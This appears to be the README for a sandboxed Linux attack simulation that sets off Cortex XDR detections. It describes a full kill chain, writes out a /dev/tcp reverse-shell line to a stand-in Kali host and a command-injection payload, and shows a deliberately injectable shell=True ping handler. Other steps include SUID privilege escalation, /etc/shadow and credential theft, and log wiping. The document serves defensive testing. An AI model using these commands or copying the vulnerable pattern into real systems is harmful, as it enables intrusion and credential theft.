# Linux EDR attack simulation (Cortex XDR, detect-not-prevent)

A live Linux kill-chain that lights up a **Cortex XDR** tenant with a broad
spread of detections for showcase purposes. Attacks are **detected, not
prevented** (the tenant policy is in detect mode, so nothing is blocked or
quarantined out from under the demo).

> **Sandbox / demo only.** Run this exclusively against the isolated lab you
> own (AWS account `059865586885`, `ap-southeast-1`). Everything is confined to
> the lab VPC; nothing is exposed to the internet.

This is the Linux counterpart of [`../windows-edr`](../windows-edr). It targets a
standalone Linux EC2 box (`singlife-lab-linux`) with the Cortex agent installed
from the **`singlife-lab-linux`** installation package. It is a **different
scenario** from the Linux/K8s Spring4Shell bank attacker in [`../`](../)
(`attack.sh`).

---

## Architecture

```
  Kali attacker (172.31.19.214)                 linux victim  singlife-lab-linux (172.31.21.25)
  ─────────────────────────────                 ────────────────────────────────────────────────
  :80    http.server  (payload pull)  <───────  pulls chain_linux.sh
  :4444  nc reverse-shell listener    <───────  bash -i >& /dev/tcp/KALI/4444  (P3)
  /root/www: chain_linux.sh            ───────> :8080 LabDiagWeb (python3, OS cmd injection /ping?host=)
                                                       │
                                                       │  foothold: svc_web  ──(SUID find GTFObin)──> root
                                                       ▼
                                                 P8 lateral: TCP/22 scan + SSH attempt (probe only)
```

Causality roots at the **exploited process** (`python3`, the web app), not the
SSM agent, because the payload is delivered through a real command injection.
Single leg (vs the Windows 3-leg): the injection detaches (`setsid nohup … &`)
and pulls + runs the full P0–P8 chain.

The kill chain ([`payloads/chain_linux.sh`](payloads/chain_linux.sh)):

| Phase | TTP (MITRE) | What it does |
|-------|-------------|--------------|
| **P0** Discovery | T1082/T1033/T1057/T1087/T1552 | `id`, `uname`, `/etc/passwd`, `ps`, `sudo -l`, listeners, env, history |
| **P1** Malware exec | T1105/T1204 | downloads + runs the **WildFire test ELF** |
| **P2** Credential access | T1003.008/T1552.001/T1552.004 | `cat /etc/shadow` (denied → access-attempt alert), SSH key, AWS creds, secret grep |
| **P3** Reverse shell | T1059.004 | `bash -i >& /dev/tcp/KALI/4444` back to the Kali listener |
| **P4** Privilege escalation | T1548.001/T1068 | SUID `find` GTFObin → `-exec /bin/sh -p` → **root**; dumps `/etc/shadow`, drops a SUID `rootbash` |
| **P5** Persistence | T1053.003/T1543.002/T1546.004/T1098.004/T1574.006 | cron.d job, systemd unit, `.bashrc` hook, `authorized_keys`, `ld.so.preload` (written then removed) |
| **P6** Defense evasion | T1070.002/003/006 | truncate `secure`/`audit.log`, timestomp, `history -c` |
| **P7** Impact | T1486/T1496 | 120-file ransomware **canary** (`.locked` + ransom note), crypto-miner behavior |
| **P8** Lateral movement | T1046/T1021.004 | TCP/22 scan of neighbours + SSH attempt (**probe only**, does not compromise them) |

Persistence payloads are **benign** — the detection is the *mechanism* (writing
to cron.d / a unit / `authorized_keys` / `ld.so.preload`), not the payload. The
`ld.so.preload` entry is written (to trip the alert) then immediately removed to
keep the box stable. No self-re-execution loop.

Typical yield: a **Cortex case** on host `singlife-lab-linux` (`svc_web`) with
several alerts (Analytics BIOCs — Image Load, credential access, SUID privesc,
reverse shell, WildFire). Linux generates fewer discrete alerts than the Windows
scenario and **ingests slower** (Analytics BIOCs can lag 10–30 min).

> **Last verified run:** 2026-09-12 — Case **2946** on `ip-172-31-21-25`
> (`svc_web`), 4 alerts (2 high / 2 med), detect-not-prevent. On-box proof:
> `root_proof.txt` euid=0, `shadow_dump.txt`, reverse shell connected to Kali,
> 120 `.locked` canary files, WildFire ELF, persistence artifacts.

---

## Fast path — box is still alive (the usual case)

```bash
aws sso login --profile AWSAdministratorAccess-059865586885

cd attacker/linux-edr
# 1. make sure chain_linux.sh is staged on Kali's payload server:
./ssmrun.sh "$KALI_ID" AWS-RunShellScript <(echo 'ls -la /root/www/chain_linux.sh; pgrep -af "http.server 80"')
# (if missing: copy payloads/chain_linux.sh to Kali /root/www and start `python3 -m http.server 80`)

# 2. detonate
./detonate.sh          # starts nc :4444, fires the injection (prints DETONATION_START_UTC)
```

Then verify on the tenant (Cortex lags a few minutes; Linux BIOCs up to ~30 min):

```bash
START=<DETONATION_START_UTC minus 1 min> END=<+30 min> \
  /Users/bechong/Documents/github/sirius/backend/.venv/bin/python verify_cortex.py
```

`detonate.sh` reads [`env.txt`](env.txt) for instance IDs / IPs — **update that
file if the box was rebuilt with a new ID/IP.**

---

## Prerequisites

- Valid SSO: `aws sso login --profile AWSAdministratorAccess-059865586885`.
- Box driven via **SSM RunCommand only** (corp net blocks outbound 22). See
  [`ssmrun.sh`](ssmrun.sh).
- On the linux box:
  - Cortex XDR agent installed (`singlife-lab-linux` package via the Makeself
    `.sh` installer), `cortex` service running, tenant policy in **detect** mode.
  - Vuln app running: `LabDiagWeb` (:8080, `python3`) — the `labdiag.service`
    systemd unit from [`setup_linux_victim.sh`](setup_linux_victim.sh), running
    as `svc_web` so `python3` is the persistent Causality Group Owner.
  - SUID misconfig present: `/opt/labapp/suid_find` (root-owned, mode 4755).
  - Fake credential bait: `~svc_web/.ssh/id_rsa`, `~svc_web/.aws/credentials`.
- Kali staging: `chain_linux.sh` in `/root/www`; payload server on :80.
- Security-group rules: Kali→linux `8080`; linux→Kali `80` (payload pull) +
  `4444` (reverse shell). **The 4444 rule is new vs the Windows lab** — add it
  if missing (see below).

### Add the reverse-shell SG rule (linux → Kali :4444)

```bash
source env.txt
aws ec2 authorize-security-group-ingress --group-id "$KALI_SG" \
  --ip-permissions "IpProtocol=tcp,FromPort=4444,ToPort=4444,UserIdGroupPairs=[{GroupId=$LAB_SG}]"
```

(Same SG-drift caveat as the Windows lab: don't `terraform apply` to fix payload
rules — repair surgically. See `../windows-edr/README.md`.)

---

## Rebuilding the victim (box destroyed / fresh)

Run [`setup_linux_victim.sh`](setup_linux_victim.sh) on the box as root via SSM:

```bash
source env.txt
./ssmrun.sh "$LINUX_ID" AWS-RunShellScript setup_linux_victim.sh
```

It creates the `svc_web` service account + fake creds, the command-injectable
web app (`/opt/labapp/app.py`, `subprocess.run("ping -c 1 "+host, shell=True)`)
as `labdiag.service`, and the SUID `find` misconfig — then self-tests the
injection (`/ping?host=127.0.0.1;id` must print `uid=…svc_web`). The Cortex
agent itself is installed by the Sirius `terraform/lab-endpoints` project (the
`singlife-lab-linux_sh.tar.gz` Makeself installer).

---

## Verify

`detonate.sh` prints `DETONATION_START_UTC`. Feed a tight window to
[`verify_cortex.py`](verify_cortex.py) and bucket client-side by host
(`ip-172-31-21-25`). `get_alerts` does **not** allow server-side host/name
filtering (HTTP 500) and is intermittently flaky — `get_incidents` is the
reliable path; look for the case whose description names
`ip-172-31-21-25 … user svc_web`.

On-box proof (in `/tmp/.labx/` on the victim):

- `root_proof.txt` — `id` showing `euid=0(root)` (P4 privesc worked)
- `shadow_dump.txt` — real `/etc/shadow` read as root
- `canary/` — 120 `*.locked` files + `README_RESTORE_FILES.txt`
- `wf.elf` (timestomped to 2020), `passwd.copy`
- Kali `/root/revshell.log` — the P3 reverse-shell connect
- Kali `httpd.log` — `GET /chain_linux.sh` at detonation time

---

## Troubleshooting

**Injection returns 000 / chain doesn't run** — the app's `subprocess.run` has a
20s timeout; the payload MUST detach (`setsid nohup … </dev/null &`), which
`detonate.sh` does. Confirm via `/tmp/labchain.log` on the victim, not the curl
exit.

**No reverse shell** — the linux→Kali :4444 SG rule is missing (add it, above)
or the `nc` listener already exited (it auto-exits after 60s; re-run detonate).

**No alerts after 5 min** — Linux Analytics BIOCs lag; widen the window to +30
min and re-query `get_incidents`. The on-box artifacts confirm the chain ran
regardless of ingestion timing.

**Payload pull fails (curl to Kali :80)** — payload server not running or the
linux→Kali :80 SG rule drifted off. Start `python3 -m http.server 80` in
`/root/www` on Kali and re-add the rule.

---

## Files

| File | Purpose |
|------|---------|
| [`env.txt`](env.txt) | Current instance IDs / IPs / SG IDs (update on rebuild) |
| [`ssmrun.sh`](ssmrun.sh) | Run a command file on a box via SSM RunCommand |
| [`setup_linux_victim.sh`](setup_linux_victim.sh) | Rebuild the vuln app + svc_web + SUID misconfig + fake creds |
| [`detonate.sh`](detonate.sh) | Start nc :4444 + fire the command injection from Kali |
| [`payloads/chain_linux.sh`](payloads/chain_linux.sh) | P0–P8 kill chain (no secrets) |
| [`verify_cortex.py`](verify_cortex.py) | Query the tenant for the resulting alerts/case |
